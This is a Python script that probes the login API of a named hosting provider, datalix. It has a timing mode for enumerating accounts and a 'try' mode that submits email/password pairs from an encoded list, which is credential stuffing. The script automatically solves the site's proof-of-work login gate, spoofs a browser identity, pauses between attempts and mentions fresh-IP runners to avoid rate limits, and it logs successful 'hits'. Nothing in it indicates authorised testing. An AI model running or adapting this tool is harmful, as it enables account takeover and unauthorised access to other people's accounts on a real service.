#!/usr/bin/env python3
"""panel_probe: datalix login2 timing/credential probe from a fresh-IP runner.
Inputs (env):
  MODE: timing | try
  TARGETS_GZ_B64: gzip+base64 of lines. timing: "<email>"; try: "<email>\t<password>"
  PAUSE: seconds between attempts (default 0.8)
  MAX_REQ: max login2 requests (default 28)
  TAG: label
Prints "RES <json>" lines; stops on HTTP 429.
"""
import base64, gzip, hashlib, http.client, json, os, ssl, sys, time

HOST = "backend.datalix.de"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
BASE_HDRS = {
    "User-Agent": UA,
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "en-US,en;q=0.9",
    "Origin": "https://datalix.de",
    "Referer": "https://datalix.de/admin/",
    "LANGUAGE": "en",
    "Connection": "keep-alive",
}

class Conn:
    def __init__(self):
        self.c = None
    def _new(self):
        ctx = ssl.create_default_context()
        return http.client.HTTPSConnection(HOST, 443, timeout=25, context=ctx)
    def req(self, method, path, body=None, headers=None):
        h = dict(BASE_HDRS)
        if headers: h.update(headers)
        for attempt in range(2):
            try:
                if self.c is None:
                    self.c = self._new()
                t0 = time.time()
                self.c.request(method, path, body=body, headers=h)
                r = self.c.getresponse()
                data = r.read()
                dt = time.time() - t0
                hdrs = {k.lower(): v for k, v in r.getheaders()}
                if hdrs.get("connection", "").lower() == "close":
                    self.c.close(); self.c = None
                return r.status, hdrs, data.decode("utf-8", "replace"), dt
            except Exception:
                try: self.c.close()
                except Exception: pass
                self.c = None
                if attempt == 1:
                    return 0, {}, "", 0.0

def udec(s):
    from urllib.parse import urlencode
    return urlencode(s).encode()

def lzb(d):
    t = 0
    for b in d:
        if b == 0:
            t += 8; continue
        for _ in range(8):
            if b & 0x80: break
            t += 1; b = (b << 1) & 0xFF
        break
    return t

def solve_pow(tok, diff):
    if not diff: return None
    n = 0
    while n < 8388608:
        if lzb(hashlib.sha256((tok + "." + str(n)).encode()).digest()) >= diff:
            return str(n)
        n += 1
    return None

def login(c, email, password, tag):
    rec = None
    for attempt in range(3):
        st, hdrs, raw, dt = c.req("GET", "/v1/user/challenge")
        try: cj = json.loads(raw)
        except Exception: cj = {}
        tok = cj.get("token"); diff = cj.get("pow_difficulty", 0) or 0
        powv = solve_pow(tok, diff) if (tok and diff) else None
        h = {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}
        if tok: h["X-Login-Token"] = tok
        if powv is not None: h["X-Login-Pow"] = powv
        st, hdrs, raw, dt = c.req("POST", "/v1/user/login2", body=udec({"email": email, "password": password}), headers=h)
        try: j = json.loads(raw)
        except Exception: j = raw[:300]
        rec = {
            "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
            "email": email, "tag": tag,
            "pw_last4": password[-4:], "pw_len": len(password),
            "pw_sha8": hashlib.sha256(password.encode()).hexdigest()[:8],
            "status": st, "dt": round(dt, 3), "resp": j,
            "set-cookie": (hdrs.get("set-cookie") or "")[:200],
            "retry-after": hdrs.get("retry-after", ""), "attempt": attempt,
        }
        print("RES " + json.dumps(rec, ensure_ascii=False), flush=True)
        if st == 403 and isinstance(j, dict) and j.get("error") == "login_gate_rejected" and attempt < 2:
            time.sleep(1.5); continue
        break
    return rec

def main():
    mode = os.environ.get("MODE", "timing")
    tag = os.environ.get("TAG", "runner")
    pause = float(os.environ.get("PAUSE", "0.8"))
    maxreq = int(os.environ.get("MAX_REQ", "28"))
    raw = gzip.decompress(base64.b64decode(os.environ["TARGETS_GZ_B64"].strip())).decode("utf-8", "replace")
    lines = [l for l in raw.splitlines() if l.strip() and not l.startswith("#")]
    print(f"START mode={mode} tag={tag} targets={len(lines)} maxreq={maxreq}", flush=True)
    c = Conn()
    n = 0; hits = 0
    for line in lines:
        if n >= maxreq: break
        if mode == "try":
            parts = line.split("\t")
            email = parts[0]; pw = parts[1] if len(parts) > 1 else ""
        else:
            email = line.strip(); pw = "Kp7vQ2mX9rT4wZ8n"
        rec = login(c, email.strip(), pw, tag); n += 1
        if rec["status"] in (200, 401): hits += 1
        if rec["status"] == 429:
            print("RATE_LIMITED after", n, flush=True); break
        time.sleep(pause)
    print("SUMMARY " + json.dumps({"tag": tag, "mode": mode, "req": n, "hits": hits}), flush=True)

if __name__ == "__main__":
    main()
